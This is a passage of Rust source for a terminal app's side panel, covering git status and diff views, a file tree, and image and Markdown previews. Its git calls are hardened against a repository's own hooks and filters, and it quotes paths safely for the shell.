//! Side panel: git changes, file tree and a diff/file viewer for the focused pane's folder, plus the
//! Launchpad, History and AI usage views (drawn by `launchpad.rs`, `history.rs` and `usage_ui.rs`).
//!
//! All filesystem and git work happens on a background thread that refreshes about once a
//! second; the UI only reads the latest snapshot, so it never blocks rendering.

use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::mpsc::{channel, RecvTimeoutError, Sender};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime};

use egui::{pos2, vec2, Align2, Color32, FontId, Id, Rect, RichText, Sense};

use crate::theme::{c32, lerp_color, Theme};

const CLICK: Sense = Sense { click: true, drag: false, focusable: false };
const ROW_H: f32 = 22.0;
const RECENT_SECS: f32 = 90.0;
const MAX_CHANGES: usize = 500;
const MAX_DIR_ENTRIES: usize = 2000;
const MAX_VIEW_LINES: usize = 20_000;
const MAX_PREVIEW_BYTES: u64 = 512 * 1024;
const MAX_IMAGE_BYTES: u64 = 64 * 1024 * 1024;
/// Larger images are downscaled before upload (GPU texture limits, memory).
const MAX_IMAGE_SIDE: u32 = 4096;

const IMAGE_EXTS: &[&str] = &["png", "jpg", "jpeg", "gif", "webp", "bmp", "ico", "svg", "tif", "tiff", "avif", "heic"];
/// The subset we can decode for the viewer.
const DECODABLE_EXTS: &[&str] = &["png", "jpg", "jpeg", "gif", "webp", "bmp", "ico"];

fn ext_in(p: &Path, list: &[&str]) -> bool {
    p.extension().and_then(|e| e.to_str()).is_some_and(|e| list.iter().any(|x| x.eq_ignore_ascii_case(e)))
}

pub fn is_image(p: &Path) -> bool {
    ext_in(p, IMAGE_EXTS)
}

/// The Explorer icon for a path, and its color (taken from the theme's ANSI palette).
pub fn file_icon(path: &Path, is_dir: bool, open: bool, theme: &Theme) -> (crate::icons::Icon, Color32) {
    use crate::icons::Icon;
    let pal = |i: usize| c32(theme.palette[i]);
    if is_dir {
        return (if open { Icon::FolderOpen } else { Icon::Folder }, theme.accent2);
    }
    let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("").to_ascii_lowercase();
    let ext = path.extension().and_then(|e| e.to_str()).unwrap_or("").to_ascii_lowercase();
    match name.as_str() {
        ".gitignore" | ".gitattributes" | ".gitmodules" => return (Icon::Git, pal(1)),
        "dockerfile" | "makefile" | "justfile" | "cmakelists.txt" | ".editorconfig" => return (Icon::Gear, pal(4)),
        "license" | "licence" | "copying" => return (Icon::FileText, pal(3)),
        _ if name.ends_with(".lock") || name == "package-lock.json" => return (Icon::Lock, theme.muted),
        _ if name.starts_with(".env") => return (Icon::FileConfig, pal(3)),
        _ => {}
    }
    match ext.as_str() {
        "rs" => (Icon::FileCode, pal(1)),
        "py" | "pyi" => (Icon::FileCode, pal(4)),
        "js" | "mjs" | "cjs" | "jsx" => (Icon::FileCode, pal(3)),
        "ts" | "mts" | "tsx" => (Icon::FileCode, pal(12)),
        "go" | "dart" => (Icon::FileCode, pal(6)),
        "c" | "h" | "cc" | "cpp" | "cxx" | "hpp" | "hh" | "m" | "mm" | "cs" | "zig" | "nim" => (Icon::FileCode, pal(4)),
        "java" | "kt" | "kts" | "scala" | "swift" | "rb" | "php" | "html" | "htm" | "vue" | "svelte" => (Icon::FileCode, pal(9)),
        "css" | "scss" | "sass" | "less" => (Icon::FileCode, pal(5)),
        "lua" | "hs" | "ml" | "ex" | "exs" | "erl" | "clj" | "el" | "r" | "jl" | "sql" | "wgsl" | "glsl" | "hlsl" => (Icon::FileCode, pal(6)),
        "json" | "jsonc" | "json5" | "toml" | "yaml" | "yml" | "ini" | "cfg" | "conf" | "xml" | "plist" | "ron" | "nix" | "csv" | "tsv" => {
            (Icon::FileConfig, pal(3))
        }
        "sh" | "bash" | "zsh" | "fish" | "ps1" | "bat" | "cmd" | "nu" => (Icon::FileScript, pal(2)),
        "md" | "mdx" | "markdown" | "txt" | "rst" | "adoc" | "org" | "tex" | "pdf" | "doc" | "docx" | "odt" | "rtf" => (Icon::FileText, pal(12)),
        "zip" | "tar" | "gz" | "tgz" | "xz" | "bz2" | "zst" | "7z" | "rar" | "deb" | "rpm" | "jar" | "whl" | "crate" => (Icon::Archive, pal(5)),
        "lock" | "pem" | "key" | "crt" | "gpg" | "asc" => (Icon::Lock, theme.muted),
        "mp3" | "wav" | "flac" | "ogg" | "opus" | "m4a" | "aac" | "mp4" | "mkv" | "webm" | "mov" | "avi" => (Icon::Media, pal(13)),
        "ttf" | "otf" | "woff" | "woff2" => (Icon::Font, pal(14)),
        _ if is_image(path) => (Icon::Image, theme.accent2),
        _ => (Icon::File, Color32::from_gray(150)),
    }
}

// ------------------------------------------------------------------------------------------ data

#[derive(Clone, Copy, PartialEq, Eq)]
pub enum ChangeKind {
    Modified,
    Added,
    Deleted,
    Renamed,
    Untracked,
    Conflict,
    Other,
}

impl ChangeKind {
    fn from_xy(x: char, y: char) -> Self {
        if x == '?' {
            return Self::Untracked;
        }
        if x == 'U' || y == 'U' || (x == 'A' && y == 'A') || (x == 'D' && y == 'D') {
            return Self::Conflict;
        }
        match if x != ' ' { x } else { y } {
            'M' | 'T' => Self::Modified,
            'A' => Self::Added,
            'D' => Self::Deleted,
            'R' | 'C' => Self::Renamed,
            _ => Self::Other,
        }
    }

    fn badge(self) -> &'static str {
        match self {
            Self::Modified => "M",
            Self::Added => "A",
            Self::Deleted => "D",
            Self::Renamed => "R",
            Self::Untracked => "U",
            Self::Conflict => "!",
            Self::Other => "•",
        }
    }

    fn color(self, t: &Theme) -> Color32 {
        c32(match self {
            Self::Modified => t.palette[3],
            Self::Added | Self::Untracked => t.palette[2],
            Self::Deleted | Self::Conflict => t.palette[1],
            Self::Renamed => t.palette[4],
            Self::Other => t.palette[8],
        })
    }
}

pub struct Change {
    /// Repo-relative path.
    pub rel: String,
    pub kind: ChangeKind,
    /// Has staged changes in the index.
    pub staged: bool,
    /// Has unstaged working-tree changes (or is untracked).
    pub unstaged: bool,
    pub adds: Option<u32>,
    pub dels: Option<u32>,
    pub mtime: Option<SystemTime>,
}

pub struct Commit {
    pub hash: String,
    pub subject: String,
    pub when: String,
    pub date: String,
    pub author: String,
    pub email: String,
    pub coauthors: Vec<String>,
}

#[derive(Clone, Copy, PartialEq, Eq)]
pub enum Agent {
    Claude,
    Gemini,
}

impl Commit {
    /// AI agent that wrote or co-wrote this commit, from the author or Co-authored-by trailers.
    pub fn agent(&self) -> Option<Agent> {
        let who = std::iter::once(format!("{} {}", self.author, self.email)).chain(self.coauthors.iter().cloned());
        let mut found = None;
        for w in who {
            let w = w.to_lowercase();
            if w.contains("claude") || w.contains("anthropic") {
                return Some(Agent::Claude);
            }
            if w.contains("gemini") || w.contains("antigravity") {
                found = Some(Agent::Gemini);
            }
        }
        found
    }
}

pub struct GitInfo {
    pub branch: String,
    pub ahead: u32,
    pub behind: u32,
    pub changes: Vec<Change>,
    pub truncated: bool,
    pub commits: Vec<Commit>,
    /// Absolute paths of ignored files/dirs (dimmed in the tree).
    pub ignored: HashSet<PathBuf>,
    /// Absolute path -> change kind (colors the tree).
    pub by_path: HashMap<PathBuf, ChangeKind>,
}

pub struct Entry {
    pub name: String,
    pub path: PathBuf,
    pub is_dir: bool,
    pub mtime: Option<SystemTime>,
}

pub struct Snapshot {
    /// The folder being followed (focused pane's cwd).
    pub dir: PathBuf,
    /// Repo root, or `dir` when not in a repo.
    pub root: PathBuf,
    pub git: Option<GitInfo>,
    pub tree: HashMap<PathBuf, Vec<Entry>>,
    /// Flat list of files under `root` (for the Explorer quick-filter box).
    pub all_files: Vec<PathBuf>,
}

#[derive(Clone, Copy, PartialEq, Eq)]
pub enum LineKind {
    Meta,
    Hunk,
    Add,
    Del,
    Context,
}

pub struct FileView {
    pub title: String,
    pub abs: PathBuf,
    pub is_diff: bool,
    pub lines: Vec<(LineKind, String)>,
    pub max_len: usize,
    pub adds: u32,
    pub dels: u32,
    pub note: Option<String>,
    /// Decoded image (image files only); uploaded to a texture by the UI.
    pub image: Option<egui::ColorImage>,
    /// Markdown source, for `.md` files (shown rendered when the toggle is on).
    pub markdown: Option<String>,
}

/// Text selection in the viewer: anchor and cursor, each `(line, column)` in chars.
type Sel = ((usize, usize), (usize, usize));

// ---------------------------------------------------------------------------------------- worker

/// What the worker keeps refreshing.
#[derive(Clone, Default, PartialEq)]
struct Watch {
    /// The followed folder (focused pane's cwd).
    dir: Option<PathBuf>,
    /// Expanded folders, across every Explorer section.
    expanded: Vec<PathBuf>,
    /// Extra Explorer folders (each shown as its own section).
    extras: Vec<PathBuf>,
    show_hidden: bool,
}

enum Req {
    Watch(Watch),
    Diff { root: PathBuf, rel: String, untracked: bool },
    Preview(PathBuf, String),
    /// Stage (`stage = true`) or unstage (`stage = false`) a file in `root`.
    GitStage { root: PathBuf, rel: String, stage: bool },
}

/// Git, kept from running a repository's own programs. The sidebar runs git in whatever folder the focused
/// pane is in, often a repository just cloned or unpacked: its config may name an fsmonitor, hooks or
/// signature checks, and a bare repository buried in a clone (its files are plain tracked files) brings its
/// config along. Settings given here win over the repository's.
fn git_cmd(dir: &Path) -> Command {
    let mut c = Command::new("git");
    c.args(["-c", "core.fsmonitor=false", "-c", "core.hooksPath=/dev/null", "-c", "safe.bareRepository=explicit", "-c", "log.showSignature=false"])
        .arg("-C")
        .arg(dir)
        // Never take index.lock: don't fight with git commands the agent runs.
        .env("GIT_OPTIONAL_LOCKS", "0")
        .stdin(Stdio::null())
        .stderr(Stdio::null());
    c
}

fn git(dir: &Path, args: &[&str]) -> Option<Vec<u8>> {
    let mut cmd = git_cmd(dir);
    let (sub, rest) = args.split_first()?;
    // status and diff read work-tree files through the clean filters .gitattributes names: those the
    // repository's own config defines are switched off (the user's own, git-lfs say, stay), and diff runs
    // no external diff or textconv program.
    if matches!(*sub, "status" | "diff") {
        let local = local_filters(dir);
        cmd.env("GIT_CONFIG_COUNT", local.len().to_string());
        for (i, key) in local.iter().enumerate() {
            let off = if std::os::unix::ffi::OsStrExt::as_bytes(key.as_os_str()).ends_with(b".required") { "false" } else { "" };
            cmd.env(format!("GIT_CONFIG_KEY_{i}"), key).env(format!("GIT_CONFIG_VALUE_{i}"), off);
        }
    }
    cmd.arg(sub);
    if *sub == "diff" {
        cmd.args(["--no-ext-diff", "--no-textconv"]);
    }
    // A submodule's own work tree is checked by a git inside it, which reads that submodule's config (and
    // its filters): only a submodule moved to another commit shows.
    if matches!(*sub, "status" | "diff") {
        cmd.arg("--ignore-submodules=dirty");
    }
    run_for(cmd.args(rest), GIT_TIMEOUT)
}

/// The longest a sidebar git call may take. Git has no timeout of its own, and one folder can make it wait
/// forever (a FIFO where `.git/info/exclude` should be): the sidebar thread would stop for good.
const GIT_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(20);

/// Runs `cmd` and returns its output if it succeeds within `limit`; otherwise kills it.
fn run_for(cmd: &mut Command, limit: std::time::Duration) -> Option<Vec<u8>> {
    use std::io::Read;
    let mut child = cmd.stdout(Stdio::piped()).spawn().ok()?;
    let mut out = child.stdout.take()?;
    let reader = std::thread::Builder::new().name("s-term-git-out".into()).spawn(move || {
        let mut v = Vec::new();
        let _ = out.read_to_end(&mut v);
        v
    });
    let start = std::time::Instant::now();
    let mut nap = std::time::Duration::from_micros(500);
    let status = loop {
        match child.try_wait() {
            Ok(Some(st)) => break st,
            Ok(None) if start.elapsed() < limit => {
                std::thread::sleep(nap);
                nap = (nap * 2).min(std::time::Duration::from_millis(20));
            }
            _ => {
                let _ = child.kill();
                let _ = child.wait();
                return None; // the reader ends once whatever holds the pipe goes
            }
        }
    };
    let out = reader.ok()?.join().ok()?;
    status.success().then_some(out)
}

/// The filter settings (`filter.<name>.clean`, `smudge`, `process`, `required`) that the repository's own
/// config sets, or a file it includes.
fn local_filters(dir: &Path) -> Vec<std::ffi::OsString> {
    use std::os::unix::ffi::OsStrExt;
    let args = ["config", "--includes", "--show-scope", "--name-only", "-z", "--get-regexp", r"^filter\..*\.(clean|smudge|process|required)$"];
    // (`git config` exits 1 when nothing matches: the output is read either way.)
    let out = run_for(git_cmd(dir).args(args), GIT_TIMEOUT).unwrap_or_default();
    let mut parts = out.split(|&b| b == 0);
    let mut keys = vec![];
    while let (Some(scope), Some(key)) = (parts.next(), parts.next()) {
        if !matches!(scope, b"global" | b"system") && !key.is_empty() {
            keys.push(std::ffi::OsStr::from_bytes(key).to_os_string());
        }
    }
    keys
}

fn nul_split(raw: &[u8]) -> Vec<String> {
    raw.split(|&b| b == 0).filter(|s| !s.is_empty()).map(|s| String::from_utf8_lossy(s).into_owned()).collect()
}

fn parse_branch(h: &str) -> (String, u32, u32) {
    let (head, track) = match h.split_once(" [") {
        Some((a, b)) => (a, b.trim_end_matches(']')),
        None => (h, ""),
    };
    let head = head.strip_prefix("No commits yet on ").unwrap_or(head);
    let branch = head.split("...").next().unwrap_or(head).to_string();
    let mut ahead = 0;
    let mut behind = 0;
    for part in track.split(", ") {
        if let Some(n) = part.strip_prefix("ahead ") {
            ahead = n.parse().unwrap_or(0);
        } else if let Some(n) = part.strip_prefix("behind ") {
            behind = n.parse().unwrap_or(0);
        }
    }
    (branch, ahead, behind)
}

fn numstat(root: &Path, args: &[&str], out: &mut HashMap<String, (Option<u32>, Option<u32>)>) -> bool {
    let Some(raw) = git(root, args) else { return false };
    let items = nul_split(&raw);
    let mut i = 0;
    while i < items.len() {
        let mut f = items[i].splitn(3, '\t');
        let a: Option<u32> = f.next().and_then(|x| x.parse().ok());
        let d: Option<u32> = f.next().and_then(|x| x.parse().ok());
        let mut path = f.next().unwrap_or("").to_string();
        if path.is_empty() {
            // Rename: "a\td\t\0old\0new"
            path = items.get(i + 2).cloned().unwrap_or_default();
            i += 2;
        }
        let e = out.entry(path).or_insert((Some(0), Some(0)));
        e.0 = e.0.zip(a).map(|(x, y)| x + y);
        e.1 = e.1.zip(d).map(|(x, y)| x + y);
        i += 1;
    }
    true
}

fn count_lines(p: &Path) -> Option<u32> {
    let meta = std::fs::metadata(p).ok()?;
    if !meta.is_file() || meta.len() > MAX_PREVIEW_BYTES {
        return None;
    }
    let bytes = std::fs::read(p).ok()?;
    if bytes.contains(&0) {
        return None;
    }
    let n = bytes.iter().filter(|&&b| b == b'\n').count() as u32;
    Some(if bytes.last().is_some_and(|&b| b != b'\n') { n + 1 } else { n })
}

fn git_info(root: &Path) -> Option<GitInfo> {
    let raw = git(root, &["status", "--porcelain=v1", "-z", "-b", "--untracked-files=all"])?;
    let items = nul_split(&raw);
    let (mut branch, mut ahead, mut behind) = (String::from("?"), 0, 0);
    let mut entries = Vec::new();
    let mut i = 0;
    while i < items.len() {
        let s = &items[i];
        if let Some(h) = s.strip_prefix("## ") {
            (branch, ahead, behind) = parse_branch(h);
        } else if s.len() > 3 {
            let mut cs = s.chars();
            let (x, y) = (cs.next().unwrap_or(' '), cs.next().unwrap_or(' '));
            let staged = x != ' ' && x != '?';
            let unstaged = y != ' ' || x == '?';
            entries.push((ChangeKind::from_xy(x, y), staged, unstaged, s[3..].to_string()));
            if x == 'R' || x == 'C' {
                i += 1; // skip the old path
            }
        }
        i += 1;
    }

    let mut stats = HashMap::new();
    if !numstat(root, &["diff", "--numstat", "-z", "HEAD"], &mut stats) {
        numstat(root, &["diff", "--numstat", "-z", "--cached"], &mut stats);
        numstat(root, &["diff", "--numstat", "-z"], &mut stats);
    }

    let truncated = entries.len() > MAX_CHANGES;
    let mut by_path = HashMap::new();
    let mut changes: Vec<Change> = entries
        .into_iter()
        .take(MAX_CHANGES)
        .map(|(kind, staged, unstaged, rel)| {
            let abs = root.join(&rel);
            by_path.insert(abs.clone(), kind);
            let (adds, dels) = match stats.get(&rel) {
                Some(&(a, d)) => (a, d),
                None if kind == ChangeKind::Untracked => (count_lines(&abs), Some(0)),
                None => (None, None),
            };
            let mtime = std::fs::metadata(&abs).and_then(|m| m.modified()).ok();
            Change { rel, kind, staged, unstaged, adds, dels, mtime }
        })
        .collect();
    // Most recently touched first: that's what you want to see while an agent works.
    changes.sort_by(|a, b| b.mtime.cmp(&a.mtime).then_with(|| a.rel.cmp(&b.rel)));

    let fmt = "--format=%h%x1f%s%x1f%cr%x1f%cd%x1f%an%x1f%ae%x1f%(trailers:key=Co-authored-by,valueonly,separator=%x1e)";
    let commits = git(root, &["log", "-10", "-z", "--date=format:%Y-%m-%d %H:%M", fmt])
        .map(|raw| nul_split(&raw).iter().filter_map(|c| parse_commit(c)).collect())
        .unwrap_or_default();

    let ignored = git(root, &["ls-files", "-z", "-o", "-i", "--exclude-standard", "--directory"])
        .map(|raw| nul_split(&raw).into_iter().map(|p| root.join(p.trim_end_matches('/'))).collect())
        .unwrap_or_default();

    Some(GitInfo { branch, ahead, behind, changes, truncated, commits, ignored, by_path })
}

fn parse_commit(c: &str) -> Option<Commit> {
    let mut f = c.trim_start_matches('\n').splitn(7, '\x1f');
    Some(Commit {
        hash: f.next()?.into(),
        subject: f.next()?.into(),
        when: f.next()?.into(),
        date: f.next()?.into(),
        author: f.next()?.into(),
        email: f.next()?.into(),
        coauthors: f.next().unwrap_or("").split('\x1e').map(|s| s.trim().to_string()).filter(|s| !s.is_empty()).collect(),
    })
}

/// `46 minutes ago` -> `46m`, `3 days ago` -> `3d`.
fn short_age(rel: &str) -> String {
    let mut it = rel.split_whitespace();
    let (Some(n), Some(unit)) = (it.next(), it.next()) else { return rel.to_string() };
    let u = match unit.trim_end_matches(',') {
        u if u.starts_with("second") => "s",
        u if u.starts_with("minute") => "m",
        u if u.starts_with("hour") => "h",
        u if u.starts_with("day") => "d",
        u if u.starts_with("week") => "w",
        u if u.starts_with("month") => "mo",
        u if u.starts_with("year") => "y",
        _ => return rel.to_string(),
    };
    format!("{n}{u}")
}

/// Stable color per author.
fn author_color(name: &str) -> Color32 {
    let h = name.bytes().fold(2166136261u32, |a, b| (a ^ b as u32).wrapping_mul(16777619));
    let hue = (h % 360) as f32 / 360.0;
    egui::ecolor::Hsva::new(hue, 0.45, 0.85, 1.0).into()
}

fn initials(name: &str) -> String {
    let mut it = name.split_whitespace().filter_map(|w| w.chars().next());
    let a = it.next().unwrap_or('?');
    match it.next_back() {
        Some(b) => format!("{}{}", a.to_uppercase(), b.to_uppercase()),
        None => a.to_uppercase().collect(),
    }
}

fn list_dir(dir: &Path, show_hidden: bool) -> Vec<Entry> {
    let Ok(rd) = std::fs::read_dir(dir) else { return Vec::new() };
    let mut v: Vec<Entry> = rd
        .filter_map(|e| e.ok())
        .filter(|e| e.file_name() != ".git" && (show_hidden || !e.file_name().to_string_lossy().starts_with('.')))
        .take(MAX_DIR_ENTRIES)
        .map(|e| {
            let meta = std::fs::metadata(e.path()).ok();
            Entry {
                name: e.file_name().to_string_lossy().into_owned(),
                path: e.path(),
                is_dir: meta.as_ref().is_some_and(|m| m.is_dir()),
                mtime: meta.and_then(|m| m.modified().ok()),
            }
        })
        .collect();
    v.sort_by(|a, b| b.is_dir.cmp(&a.is_dir).then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase())));
    v
}

fn repo_root(dir: &Path) -> Option<PathBuf> {
    git(dir, &["rev-parse", "--show-toplevel"]).map(|o| PathBuf::from(String::from_utf8_lossy(&o).trim())).filter(|p| !p.as_os_str().is_empty())
}

fn list_tree(root: &Path, expanded: &[PathBuf], show_hidden: bool) -> HashMap<PathBuf, Vec<Entry>> {
    let mut tree = HashMap::new();
    tree.insert(root.to_path_buf(), list_dir(root, show_hidden));
    for e in expanded.iter().filter(|e| e.starts_with(root) && *e != root) {
        tree.insert(e.clone(), list_dir(e, show_hidden));
    }
    tree
}

/// Fast flat list of files under `root` for Explorer quick-filter (uses `git ls-files` in repos).
fn collect_all_files(root: &Path, is_repo: bool, show_hidden: bool) -> Vec<PathBuf> {
    if is_repo {
        if let Some(raw) = git(root, &["ls-files", "-z", "--cached", "--others", "--exclude-standard"]) {
            return nul_split(&raw).into_iter().take(4000).map(|p| root.join(p)).collect();
        }
    }
    let mut out = Vec::new();
    let mut stack = vec![(root.to_path_buf(), 0usize)];
    while let Some((dir, depth)) = stack.pop() {
        if out.len() >= 2000 || depth > 5 {
            continue;
        }
        for e in list_dir(&dir, show_hidden) {
            if e.is_dir {
                stack.push((e.path, depth + 1));
            } else {
                out.push(e.path);
            }
        }
    }
    out
}

/// The followed folder: its tree starts at the repository root.
fn build_snapshot(dir: &Path, expanded: &[PathBuf], show_hidden: bool) -> Snapshot {
    let repo = repo_root(dir);
    let git = repo.as_deref().and_then(git_info);
    let is_repo = repo.is_some();
    let root = repo.unwrap_or_else(|| dir.to_path_buf());
    let tree = list_tree(&root, expanded, show_hidden);
    let all_files = collect_all_files(&root, is_repo, show_hidden);
    Snapshot { dir: dir.to_path_buf(), root, git, tree, all_files }
}

/// An extra Explorer folder: its tree starts at the folder itself, colored by its repo's status.
fn build_folder(root: &Path, expanded: &[PathBuf], show_hidden: bool) -> Snapshot {
    let git = repo_root(root).as_deref().and_then(git_info);
    let tree = list_tree(root, expanded, show_hidden);
    Snapshot { dir: root.to_path_buf(), root: root.to_path_buf(), git, tree, all_files: Vec::new() }
}

fn classify(lines: impl Iterator<Item = String>, diff: bool) -> FileView {
    let mut out = Vec::new();
    let (mut adds, mut dels, mut max_len) = (0, 0, 0);
    for l in lines.take(MAX_VIEW_LINES) {
        let l = l.replace('\t', "    ");
        let kind = if !diff {
            LineKind::Context
        } else if l.starts_with("+++") || l.starts_with("---") || l.starts_with("diff ") || l.starts_with("index ") {
            LineKind::Meta
        } else if l.starts_with("@@") {
            LineKind::Hunk
        } else if l.starts_with('+') {
            adds += 1;
            LineKind::Add
        } else if l.starts_with('-') {
            dels += 1;
            LineKind::Del
        } else {
            LineKind::Context
        };
        max_len = max_len.max(l.chars().count());
        out.push((kind, l));
    }
    FileView { title: String::new(), abs: PathBuf::new(), is_diff: diff, lines: out, max_len, adds, dels, note: None, image: None, markdown: None }
}

fn load_text(abs: &Path) -> Result<String, String> {
    let meta = std::fs::metadata(abs).map_err(|e| e.to_string())?;
    if meta.len() > MAX_PREVIEW_BYTES {
        return Err(format!("File is large ({} KB); open it in an editor.", meta.len() / 1024));
    }
    let bytes = std::fs::read(abs).map_err(|e| e.to_string())?;
    if bytes.contains(&0) {
        return Err("Binary file.".into());
    }
    Ok(String::from_utf8_lossy(&bytes).into_owned())
}

fn load_diff(root: &Path, rel: &str, untracked: bool) -> FileView {
    let abs = root.join(rel);
    let mut view = if untracked {
        match load_text(&abs) {
            Ok(t) => {
                let header = [format!("new file: {rel}"), format!("@@ +1,{} @@", t.lines().count())];
                classify(header.into_iter().chain(t.lines().map(|l| format!("+{l}"))), true)
            }
            Err(e) => FileView { note: Some(e), ..classify(std::iter::empty(), true) },
        }
    } else {
        let text = [&["diff", "--no-color", "HEAD", "--", rel][..], &["diff", "--no-color", "--cached", "--", rel], &["diff", "--no-color", "--", rel]]
            .iter()
            .filter_map(|args| git(root, args))
            .map(|o| String::from_utf8_lossy(&o).into_owned())
            .find(|s| !s.trim().is_empty())
            .unwrap_or_default();
        let mut v = classify(text.lines().map(String::from), true);
        if v.lines.is_empty() {
            v.note = Some("No textual diff (binary file, or mode change only).".into());
        }
        v
    };
    view.title = rel.to_string();
    view.abs = abs;
    view
}

fn load_image(abs: &Path) -> Result<(egui::ColorImage, String), String> {
    let meta = std::fs::metadata(abs).map_err(|e| e.to_string())?;
    if meta.len() > MAX_IMAGE_BYTES {
        return Err(format!("Image is large ({} MB); open it externally.", meta.len() / (1024 * 1024)));
    }
    let img = image::ImageReader::open(abs)
        .and_then(|r| r.with_guessed_format())
        .map_err(|e| e.to_string())?
        .decode()
        .map_err(|e| format!("Can't decode image: {e}"))?;
    let (w, h) = (img.width(), img.height());
    let img = if w.max(h) > MAX_IMAGE_SIDE { img.thumbnail(MAX_IMAGE_SIDE, MAX_IMAGE_SIDE) } else { img };
    let rgba = img.to_rgba8();
    let size = [rgba.width() as usize, rgba.height() as usize];
    let kb = meta.len() / 1024;
    let info = if kb >= 1024 { format!("{w}×{h} · {:.1} MB", kb as f32 / 1024.0) } else { format!("{w}×{h} · {kb} KB") };
    Ok((egui::ColorImage::from_rgba_unmultiplied(size, rgba.as_raw()), info))
}

fn load_preview(abs: &Path, title: String) -> FileView {
    if ext_in(abs, DECODABLE_EXTS) {
        let mut view = classify(std::iter::empty(), false);
        match load_image(abs) {
            Ok((img, info)) => {
                view.image = Some(img);
                view.note = Some(info);
            }
            Err(e) => view.note = Some(e),
        }
        view.title = title;
        view.abs = abs.to_path_buf();
        return view;
    }
    let is_md = ext_in(abs, &["md", "markdown", "mdx"]);
    let mut view = match load_text(abs) {
        Ok(t) => {
            let mut v = classify(t.lines().map(String::from), false);
            if is_md {
                v.markdown = Some(t);
            }
            v
        }
        Err(e) => FileView { note: Some(e), ..classify(std::iter::empty(), false) },
    };
    view.title = title;
    view.abs = abs.to_path_buf();
    view
}

// --------------------------------------------------------------------------------------- UI state

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Tab {
    Changes,
    Files,
    Launch,
    History,
    Ai,
}

/// Things the panel wants the app to do.
pub enum UiAction {
    /// Type text into the focused terminal.
    Insert(String),
    Copy(String),
    OpenExternal(PathBuf),
    /// A file was dragged out of the panel and released at this screen position.
    Drop(PathBuf, egui::Pos2),
    /// Run, stop, show… a Launchpad launcher (by id).
    Launcher(u64, crate::launchpad::Op),
    /// Reopen, delete… a History entry (by id).
    History(u64, crate::history::Op),
    /// Go to a pane (and its tab): in this window (None) or in another S-term window (its pid).
    FocusPane(Option<u32>, crate::pane::PaneId),
    /// Answer the question an agent in this window waits on: pick this option of its menu.
    Answer(crate::pane::PaneId, crate::ctl::Menu, usize),
}

pub struct Sidebar {
    pub open: bool,
    tab: Tab,
    expanded: HashSet<PathBuf>,
    /// Expanded folders inside the extra Explorer sections (kept when the followed project changes).
    extra_expanded: HashSet<PathBuf>,
    /// Extra Explorer sections folded down to their header.
    collapsed: HashSet<PathBuf>,
    /// Relative heights of the Explorer panes, keyed by folder (the followed project is the empty path).
    pane_weights: HashMap<PathBuf, f32>,
    /// Last request sent to the worker.
    sent: Watch,
    extra_snaps: Arc<Mutex<Vec<Arc<Snapshot>>>>,
    /// "Add folder" field, while open.
    adding: Option<String>,
    /// Put the cursor in the "Add folder" field (once, when it opens).
    adding_focus: bool,
    /// Explorer quick-filter query.
    filter: String,
    /// A text field in the panel has the keyboard this frame.
    typing: bool,
    /// Folder picked in the system dialog, delivered by its thread.
    picked: Arc<Mutex<Option<PathBuf>>>,
    watching: Option<PathBuf>,
    /// The focused pane's cwd, as last reported by `follow` (the Explorer may be browsing above it).
    cwd: Option<PathBuf>,
    /// Folders the Explorer showed before each "up", most recent last ("down" returns to them).
    up_stack: Vec<PathBuf>,
    watched_root: Option<PathBuf>,
    /// The snapshot this frame's panel shows, taken in `begin`.
    shown: Option<Arc<Snapshot>>,
    last_follow: Instant,
    tx: Sender<Req>,
    snap: Arc<Mutex<Option<Arc<Snapshot>>>>,
    loaded_view: Arc<Mutex<Option<FileView>>>,
    pub viewer: Option<FileView>,
    viewer_loading: bool,
    viewer_tex: Option<egui::TextureHandle>,
    viewer_sel: Option<Sel>,
    /// 1-based line to scroll to once the file loads (Ctrl+click on `path:line`).
    viewer_jump_line: Option<usize>,
    /// 1-based line highlighted in the viewer (from `open_preview_at`).
    viewer_highlight_line: Option<usize>,
    /// Markdown files: show them rendered instead of as source.
    md_rendered: bool,
    md_cache: egui_commonmark::CommonMarkCache,
    /// File being dragged out of the panel (towards a pane).
    dragging: Option<PathBuf>,
    pub usage: crate::usage::Usage,
    pub usage_ui: crate::usage_ui::UsageUi,
    /// The AI CLIs in S-term's panes, this window's first, for the AI view (kept up to date by the app).
    pub agents: Vec<crate::usage_ui::AgentPane>,
    /// The focused pane, for the AI view's agent list.
    pub focused_pane: Option<crate::pane::PaneId>,
    launchpad: crate::launchpad::LaunchpadUi,
    history_ui: crate::history::HistoryUi,
}

fn lock<T>(m: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|e| e.into_inner())
}

fn ago(t: Option<SystemTime>) -> (String, f32) {
    let Some(secs) = t.and_then(|t| SystemTime::now().duration_since(t).ok()).map(|d| d.as_secs_f32()) else {
        return (String::new(), f32::MAX);
    };
    let s = match secs as u64 {
        0..=4 => "now".to_string(),
        s @ 5..=59 => format!("{s}s"),
        s @ 60..=3599 => format!("{}m", s / 60),
        s @ 3600..=86399 => format!("{}h", s / 3600),
        s => format!("{}d", s / 86400),
    };
    (s, secs)
}

/// Opens the system folder picker (zenity) on a background thread; the choice lands in `slot`.
pub fn pick_folder(title: &str, slot: Arc<Mutex<Option<PathBuf>>>) {
    let title = format!("--title={title}");
    let _ = std::thread::Builder::new().name("s-term-pick".into()).spawn(move || {
        let out = Command::new("zenity").args(["--file-selection", "--directory", &title]).stderr(Stdio::null()).output();
        if let Some(o) = out.ok().filter(|o| o.status.success()) {
            let p = String::from_utf8_lossy(&o.stdout).trim().to_string();
            if !p.is_empty() {
                *lock(&slot) = Some(PathBuf::from(p));
            }
        }
    });
}

/// A path as one shell word, for typing into a prompt: nothing in it acts as a key or as shell syntax.
pub fn quote(p: &str) -> String {
    if p.chars().any(char::is_control) {
        // ANSI-C quoting (bash, zsh): each control character as an escape, so none reaches the line
        // editor as a key (a name may hold ^A, ESC or CR, and the shell would act on them).
        let mut q = String::from("$'");
        for c in p.chars() {
            match c {
                '\\' | '\'' => {
                    q.push('\\');
                    q.push(c);
                }
                c if c.is_control() => c.encode_utf8(&mut [0; 4]).bytes().for_each(|b| q.push_str(&format!("\\x{b:02x}"))),
                c => q.push(c),
            }
        }
        q.push('\'');
        q
